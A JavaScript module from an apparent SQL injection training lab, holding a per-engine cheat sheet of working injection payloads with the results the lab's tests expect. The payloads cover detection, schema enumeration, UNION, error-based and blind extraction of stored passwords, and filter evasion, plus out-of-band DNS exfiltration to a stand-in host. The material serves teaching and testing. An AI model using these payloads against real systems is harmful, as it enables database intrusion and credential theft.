/* SQLi Lab · chuleta por motor. Cada entrada se ejecuta en las pruebas contra el motor del lab y, con scripts/validacion,
   contra MySQL, PostgreSQL, SQL Server y Oracle reales (resultados en docs/VALIDACION-PAYLOADS.md).
   c: contexto en que se prueba  num → WHERE id = {p}   str → WHERE nombre = '{p}'   exp → SELECT {p}
   e: qué debe ocurrir           v: texto en las filas   err: texto en el error   ms: retardo mínimo   n: número de filas */
import { L } from './util.js';

export const CH_TABLAS = [
  { name: 'productos', cols: 'id INTEGER PRIMARY KEY, nombre TEXT, precio INTEGER', rows: [[1, 'vela', 12], [2, 'jarra', 30]] },
  { name: 'usuarios', cols: 'id INTEGER PRIMARY KEY, login TEXT, clave TEXT', rows: [[1, 'admin', 's3creto'], [2, 'ana', 'luna']] },
];
export const CH_GRUPOS = [
  { id: 'det', icon: 'search', n: L('Detectar', 'Detect'), d: L('Confirma la inyección con una condición cierta y otra falsa.', 'Confirm the injection with one true and one false condition.') },
  { id: 'id', icon: 'info', n: L('Versión, usuario y base de datos', 'Version, user and database'), d: L('Lo primero que se anota en el informe.', 'The first thing to write down in the report.') },
  { id: 'esq', icon: 'network', n: L('Enumerar el esquema', 'Enumerate the schema'), d: L('Tablas y columnas desde el catálogo del motor.', 'Tables and columns from the engine catalogue.') },
  { id: 'uni', icon: 'layers', n: L('UNION', 'UNION'), d: L('Mismo número de columnas y tipos compatibles.', 'Same number of columns and compatible types.') },
  { id: 'err', icon: 'triangle-alert', n: L('Errores que muestran datos', 'Errors that show data'), d: L('Solo sirven si la página enseña el mensaje del motor.', 'Only useful if the page shows the engine message.') },
  { id: 'bli', icon: 'eye', n: L('Ciegas: condición y tiempo', 'Blind: condition and time'), d: L('Una pregunta de sí o no por petición.', 'One yes/no question per request.') },
  { id: 'txt', icon: 'code', n: L('Texto, comentarios y filtros', 'Strings, comments and filters'), d: L('Equivalencias para cuando falta un carácter.', 'Equivalents for when a character is missing.') },
  { id: 'oob', icon: 'waypoints', n: L('Fuera de banda', 'Out of band'), d: L('Necesitan permisos y salida de red. Sustituye el dominio por el de tu Collaborator.', 'They need privileges and network egress. Replace the domain with your Collaborator one.') },
];
const x = (g, c, p, es, en, e) => ({ g, c, p, n: L(es, en), e });

export const CHULETA = {
  mysql: [
    x('det', 'num', '1 AND 1=1', 'Condición cierta: la página no cambia', 'True condition: the page stays the same', { n: 1 }),
    x('det', 'num', '1 AND 1=2', 'Condición falsa: desaparece el resultado', 'False condition: the result disappears', { n: 0 }),
    x('det', 'str', "vela' AND 'a'='a", 'Entre comillas, sin comentar el final', 'Inside quotes, without commenting out the end', { n: 1 }),
    x('det', 'str', "x' OR 1=1-- -", 'Todas las filas (cuidado en UPDATE y DELETE)', 'Every row (careful in UPDATE and DELETE)', { n: 2 }),
    x('id', 'exp', 'version()', 'Versión', 'Version', { n: 1 }), x('id', 'exp', '@@version', 'Versión, sin paréntesis', 'Version, no parentheses', { n: 1 }),
    x('id', 'exp', 'current_user()', 'Usuario de la conexión', 'Connection user', { n: 1 }), x('id', 'exp', 'database()', 'Base de datos actual', 'Current database', { n: 1 }),
    x('esq', 'num', '0 UNION SELECT table_name,1 FROM information_schema.tables WHERE table_schema=database()', 'Tablas de la base actual', 'Tables in the current database', { v: 'usuarios' }),
    x('esq', 'num', "0 UNION SELECT group_concat(column_name),1 FROM information_schema.columns WHERE table_name='usuarios' AND table_schema=database()", 'Columnas en una sola fila', 'Columns in a single row', { v: 'clave' }),
    x('uni', 'num', '1 ORDER BY 2', 'Dos columnas: no falla', 'Two columns: no error', { n: 1 }), x('uni', 'num', '1 ORDER BY 3', 'La tercera no existe: error', 'The third one does not exist: error', { err: 'Unknown column' }),
    x('uni', 'num', "0 UNION SELECT concat(login,0x3a,clave),2 FROM usuarios", 'Dos campos en una columna', 'Two fields in one column', { v: 'admin:s3creto' }),
    x('uni', 'num', "0 UNION SELECT group_concat(login,0x3a,clave SEPARATOR 0x0a),2 FROM usuarios", 'Toda la tabla en una celda', 'The whole table in one cell', { v: 'ana:luna' }),
    x('err', 'num', "1 AND extractvalue(1,concat(0x7e,(SELECT clave FROM usuarios LIMIT 1)))", 'extractvalue: hasta 32 caracteres', 'extractvalue: up to 32 characters', { err: "~s3creto" }),
    x('err', 'num', "1 AND updatexml(1,concat(0x7e,(SELECT clave FROM usuarios LIMIT 1)),1)", 'updatexml: alternativa', 'updatexml: alternative', { err: '~s3creto' }),
    x('bli', 'num', "1 AND substring((SELECT clave FROM usuarios WHERE id=1),1,1)='s'", 'Primer carácter', 'First character', { n: 1 }),
    x('bli', 'num', "1 AND ascii(substring((SELECT clave FROM usuarios WHERE id=1),1,1))>114", 'Comparación para búsqueda binaria', 'Comparison for binary search', { n: 1 }),
    x('bli', 'num', '1 AND sleep(1)', 'Retardo', 'Delay', { ms: 900 }), x('bli', 'num', "1 AND if((SELECT length(clave) FROM usuarios WHERE id=1)=7,sleep(1),0)", 'Retardo condicional', 'Conditional delay', { ms: 900 }),
    x('txt', 'exp', "concat('a','b')", 'Concatenar (|| es OR)', 'Concatenate (|| is OR)', { v: 'ab' }), x('txt', 'exp', '0x61646d696e', 'Texto sin comillas: hexadecimal', 'Text without quotes: hexadecimal', { v: 'admin' }),
    x('txt', 'num', '1-- -', 'Comentario: dos guiones y un espacio', 'Comment: two dashes and a space', { n: 1 }), x('txt', 'num', '1#', 'Comentario con almohadilla (%23 en la URL)', 'Hash comment (%23 in the URL)', { n: 1 }),
    x('txt', 'num', '0/**/UNION/**/SELECT/**/clave,1/**/FROM/**/usuarios', 'Sin espacios: comentarios', 'No spaces: comments', { v: 's3creto' }), x('txt', 'num', '(0)UNION(SELECT(clave),(1)FROM(usuarios))', 'Sin espacios ni comentarios: paréntesis', 'No spaces or comments: parentheses', { v: 's3creto' }),
    x('txt', 'num', '0 /*!UNION*/ /*!SELECT*/ clave,1 FROM usuarios', 'Comentario ejecutable, solo MySQL', 'Executable comment, MySQL only', { v: 's3creto' }),
  ],
  postgres: [
    x('det', 'num', '1 AND 1=1', 'Condición cierta', 'True condition', { n: 1 }), x('det', 'num', '1 AND 1=2', 'Condición falsa', 'False condition', { n: 0 }), x('det', 'str', "vela' AND 'a'='a", 'Entre comillas', 'Inside quotes', { n: 1 }), x('det', 'str', "x' OR 1=1--", 'Todas las filas', 'Every row', { n: 2 }),
    x('id', 'exp', 'version()', 'Versión', 'Version', { v: 'PostgreSQL' }), x('id', 'exp', 'current_user', 'Usuario, sin paréntesis', 'User, no parentheses', { n: 1 }), x('id', 'exp', 'current_database()', 'Base de datos actual', 'Current database', { n: 1 }),
    x('esq', 'num', "0 UNION SELECT table_name,1 FROM information_schema.tables WHERE table_schema='public'", 'Tablas', 'Tables', { v: 'usuarios' }), x('esq', 'num', "0 UNION SELECT string_agg(column_name,','),1 FROM information_schema.columns WHERE table_name='usuarios'", 'Columnas en una fila', 'Columns in one row', { v: 'clave' }),
    x('uni', 'num', '1 ORDER BY 3', 'La tercera columna no existe', 'The third column does not exist', { err: 'ORDER BY position 3 is not in select list' }), x('uni', 'num', '0 UNION SELECT NULL,NULL', 'NULL encaja con cualquier tipo', 'NULL fits any type', { n: 1 }),
    x('uni', 'num', "0 UNION SELECT login||':'||clave,2 FROM usuarios", 'Dos campos en una columna', 'Two fields in one column', { v: 'admin:s3creto' }), x('uni', 'num', "0 UNION SELECT NULL,'a'", 'Tipo incorrecto: error', 'Wrong type: error', { err: 'invalid input syntax for type integer' }),
    x('err', 'num', '1 AND 1=CAST((SELECT clave FROM usuarios LIMIT 1) AS int)', 'El valor aparece en el error', 'The value appears in the error', { err: '"s3creto"' }), x('err', 'str', "x'||(SELECT clave::int FROM usuarios WHERE id=1)--", 'La misma idea, más corta', 'Same idea, shorter', { err: '"s3creto"' }),
    x('bli', 'num', "1 AND substr((SELECT clave FROM usuarios WHERE id=1),1,1)='s'", 'Primer carácter', 'First character', { n: 1 }), x('bli', 'num', "1 AND ascii(substr((SELECT clave FROM usuarios WHERE id=1),1,1))>114", 'Búsqueda binaria', 'Binary search', { n: 1 }),
    x('bli', 'num', '1;SELECT pg_sleep(1)', 'Retardo apilado', 'Stacked delay', { ms: 900 }), x('bli', 'num', '1 AND 1=(SELECT 1 FROM pg_sleep(1))', 'Retardo sin apilar', 'Delay without stacking', { ms: 900 }), x('bli', 'num', "1;SELECT CASE WHEN (SELECT length(clave) FROM usuarios WHERE id=1)=7 THEN pg_sleep(1) ELSE pg_sleep(0) END", 'Retardo condicional', 'Conditional delay', { ms: 900 }),
    x('txt', 'exp', "'a'||'b'", 'Concatenar', 'Concatenate', { v: 'ab' }), x('txt', 'exp', 'chr(97)||chr(98)', 'Texto sin comillas', 'Text without quotes', { v: 'ab' }), x('txt', 'exp', '$$ab$$', 'Comillas de dólar', 'Dollar quoting', { v: 'ab' }), x('txt', 'num', '1--', 'Comentario', 'Comment', { n: 1 }), x('txt', 'num', '0/**/UNION/**/SELECT/**/clave,1/**/FROM/**/usuarios', 'Sin espacios', 'No spaces', { v: 's3creto' }),
  ],
  mssql: [
    x('det', 'num', '1 AND 1=1', 'Condición cierta', 'True condition', { n: 1 }), x('det', 'num', '1 AND 1=2', 'Condición falsa', 'False condition', { n: 0 }), x('det', 'str', "vela' AND 'a'='a", 'Entre comillas', 'Inside quotes', { n: 1 }), x('det', 'str', "x' OR 1=1--", 'Todas las filas', 'Every row', { n: 2 }),
    x('id', 'exp', '@@version', 'Versión', 'Version', { v: 'Microsoft SQL Server' }), x('id', 'exp', 'suser_sname()', 'Inicio de sesión', 'Login', { n: 1 }), x('id', 'exp', 'db_name()', 'Base de datos actual', 'Current database', { n: 1 }), x('id', 'exp', "is_srvrolemember('sysadmin')", '¿Es administrador?', 'Is it an administrator?', { n: 1 }),
    x('esq', 'num', "0 UNION SELECT name,1 FROM sysobjects WHERE xtype='U'", 'Tablas', 'Tables', { v: 'usuarios' }), x('esq', 'num', "0 UNION SELECT table_name,1 FROM information_schema.tables", 'Tablas, forma estándar', 'Tables, standard form', { v: 'usuarios' }), x('esq', 'num', "0 UNION SELECT column_name,1 FROM information_schema.columns WHERE table_name='usuarios'", 'Columnas', 'Columns', { v: 'clave' }),
    x('uni', 'num', '1 ORDER BY 3', 'La tercera columna no existe', 'The third column does not exist', { err: 'ORDER BY position number 3 is out of range' }), x('uni', 'num', "0 UNION SELECT login+':'+clave,2 FROM usuarios", 'Dos campos en una columna', 'Two fields in one column', { v: 'admin:s3creto' }), x('uni', 'num', "0 UNION SELECT string_agg(login+':'+clave,','),2 FROM usuarios", 'Toda la tabla (2017 o posterior)', 'The whole table (2017 or later)', { v: 'ana:luna' }),
    x('err', 'num', '1 AND 1=CONVERT(int,(SELECT TOP 1 clave FROM usuarios))', 'CONVERT', 'CONVERT', { err: "'s3creto'" }), x('err', 'num', '1 AND 1=(SELECT TOP 1 clave FROM usuarios)', 'Conversión implícita', 'Implicit conversion', { err: "'s3creto'" }), x('err', 'num', '1 AND 1=@@version', 'La versión en el error', 'The version in the error', { err: 'Microsoft SQL Server' }),
    x('bli', 'num', "1 AND substring((SELECT clave FROM usuarios WHERE id=1),1,1)='s'", 'Primer carácter', 'First character', { n: 1 }), x('bli', 'num', "1 AND ascii(substring((SELECT clave FROM usuarios WHERE id=1),1,1))>114", 'Búsqueda binaria', 'Binary search', { n: 1 }), x('bli', 'num', "1;WAITFOR DELAY '0:0:1'", 'Retardo', 'Delay', { ms: 900 }), x('bli', 'num', "1;IF((SELECT len(clave) FROM usuarios WHERE id=1)=7) WAITFOR DELAY '0:0:1'", 'Retardo condicional', 'Conditional delay', { ms: 900 }),
    x('txt', 'exp', "'a'+'b'", 'Concatenar (+ es %2b en la URL)', 'Concatenate (+ is %2b in the URL)', { v: 'ab' }), x('txt', 'exp', 'char(97)+char(98)', 'Texto sin comillas', 'Text without quotes', { v: 'ab' }), x('txt', 'num', '1--', 'Comentario', 'Comment', { n: 1 }), x('txt', 'num', '0/**/UNION/**/SELECT/**/clave,1/**/FROM/**/usuarios', 'Sin espacios', 'No spaces', { v: 's3creto' }),
    x('oob', 'num', "1;EXEC master..xp_dirtree '\\\\x.oast.lab\\a'", 'Consulta DNS al resolver una ruta de red', 'DNS lookup when resolving a network path', { oob: 'x.oast.lab' }), x('oob', 'num', "1;DECLARE @p varchar(200);SET @p='\\\\'+(SELECT TOP 1 clave FROM usuarios)+'.oast.lab\\a';EXEC master..xp_dirtree @p", 'El dato viaja en el subdominio', 'The data travels in the subdomain', { oob: 's3creto.oast.lab' }),
  ],
  oracle: [
    x('det', 'num', '1 AND 1=1', 'Condición cierta', 'True condition', { n: 1 }), x('det', 'num', '1 AND 1=2', 'Condición falsa', 'False condition', { n: 0 }), x('det', 'str', "vela' AND 'a'='a", 'Entre comillas', 'Inside quotes', { n: 1 }), x('det', 'str', "x' OR 1=1--", 'Todas las filas', 'Every row', { n: 2 }),
    x('id', 'exp', '(SELECT banner FROM v$version WHERE rownum=1)', 'Versión', 'Version', { v: 'Oracle' }), x('id', 'exp', 'user', 'Usuario', 'User', { n: 1 }), x('id', 'exp', "sys_context('userenv','session_user')", 'Usuario, otra forma', 'User, another way', { n: 1 }),
    x('esq', 'num', '0 UNION SELECT table_name,1 FROM user_tables', 'Tus tablas', 'Your tables', { v: 'USUARIOS' }), x('esq', 'num', "0 UNION SELECT column_name,1 FROM all_tab_columns WHERE table_name='USUARIOS'", 'Columnas: el nombre va en mayúsculas', 'Columns: the name must be upper case', { v: 'CLAVE' }),
    x('uni', 'num', '1 ORDER BY 3', 'La tercera columna no existe', 'The third column does not exist', { err: 'ORA-01785' }), x('uni', 'num', '0 UNION SELECT NULL,NULL FROM dual', 'FROM dual es obligatorio hasta la versión 21', 'FROM dual is mandatory up to version 21', { n: 1 }), x('uni', 'num', "0 UNION SELECT login||':'||clave,2 FROM usuarios", 'Dos campos en una columna', 'Two fields in one column', { v: 'admin:s3creto' }), x('uni', 'num', "0 UNION SELECT listagg(login||':'||clave,',') WITHIN GROUP (ORDER BY id),2 FROM usuarios", 'Toda la tabla', 'The whole table', { v: 'ana:luna' }),
    x('err', 'num', "1 AND 1=(SELECT CASE WHEN (SELECT length(clave) FROM usuarios WHERE id=1)=7 THEN to_char(1/0) ELSE '1' END FROM dual)", 'Error condicional', 'Conditional error', { err: 'ORA-01476' }),
    x('bli', 'num', "1 AND substr((SELECT clave FROM usuarios WHERE id=1),1,1)='s'", 'Primer carácter', 'First character', { n: 1 }), x('bli', 'num', "1 AND ascii(substr((SELECT clave FROM usuarios WHERE id=1),1,1))>114", 'Búsqueda binaria', 'Binary search', { n: 1 }), x('bli', 'num', "1 AND 1=dbms_pipe.receive_message('a',1)", 'Retardo (necesita permiso sobre DBMS_PIPE)', 'Delay (needs a grant on DBMS_PIPE)', { ms: 900 }),
    x('txt', 'exp', "'a'||'b'", 'Concatenar', 'Concatenate', { v: 'ab' }), x('txt', 'exp', 'chr(97)||chr(98)', 'Texto sin comillas', 'Text without quotes', { v: 'ab' }), x('txt', 'num', '1--', 'Comentario', 'Comment', { n: 1 }), x('txt', 'num', '0/**/UNION/**/SELECT/**/clave,1/**/FROM/**/usuarios', 'Sin espacios', 'No spaces', { v: 's3creto' }),
    x('oob', 'num', "1 AND (SELECT utl_inaddr.get_host_address((SELECT clave FROM usuarios WHERE id=1)||'.oast.lab') FROM dual) IS NOT NULL", 'DNS (necesita una ACL de red)', 'DNS (needs a network ACL)', { oob: 's3creto.oast.lab' }),
  ],
  sqlite: [
    x('det', 'num', '1 AND 1=2', 'Condición falsa', 'False condition', { n: 0 }), x('det', 'str', "x' OR 1=1--", 'Todas las filas', 'Every row', { n: 2 }), x('id', 'exp', 'sqlite_version()', 'Versión', 'Version', { n: 1 }),
    x('esq', 'num', "0 UNION SELECT name,1 FROM sqlite_master WHERE type='table'", 'Tablas', 'Tables', { v: 'usuarios' }), x('esq', 'num', "0 UNION SELECT sql,1 FROM sqlite_master WHERE name='usuarios'", 'La sentencia CREATE completa', 'The full CREATE statement', { v: 'clave' }),
    x('uni', 'num', "0 UNION SELECT group_concat(login||':'||clave),2 FROM usuarios", 'Toda la tabla', 'The whole table', { v: 'admin:s3creto' }), x('bli', 'num', "1 AND substr((SELECT clave FROM usuarios WHERE id=1),1,1)='s'", 'Primer carácter', 'First character', { n: 1 }), x('txt', 'exp', "'a'||'b'", 'Concatenar', 'Concatenate', { v: 'ab' }), x('txt', 'exp', 'char(97,98)', 'Texto sin comillas', 'Text without quotes', { v: 'ab' }), x('txt', 'num', '0/**/UNION/**/SELECT/**/clave,1/**/FROM/**/usuarios', 'Sin espacios', 'No spaces', { v: 's3creto' }),
  ],
};
/* Consulta completa en la que se prueba una entrada */
export const chSql = (m, e) => (e.c === 'exp' ? `SELECT ${e.p}${m === 'oracle' ? ' FROM dual' : ''}` : e.c === 'str' ? `SELECT nombre, precio FROM productos WHERE nombre = '${e.p}'` : `SELECT nombre, precio FROM productos WHERE id = ${e.p}`);
/* ¿Se cumplió lo esperado? r: { ok, rows, error, ms, oob } */
export function chOk(e, r) {
  const t = JSON.stringify(r.rows || []), x2 = e.e;
  if (x2.err) return !r.ok && String(r.error).includes(x2.err);
  if (x2.oob) return (r.oob || []).some(o => o.host === x2.oob);
  if (!r.ok) return false;
  return x2.v ? t.includes(x2.v) : x2.ms ? r.ms >= x2.ms : r.rows.length === x2.n;
}
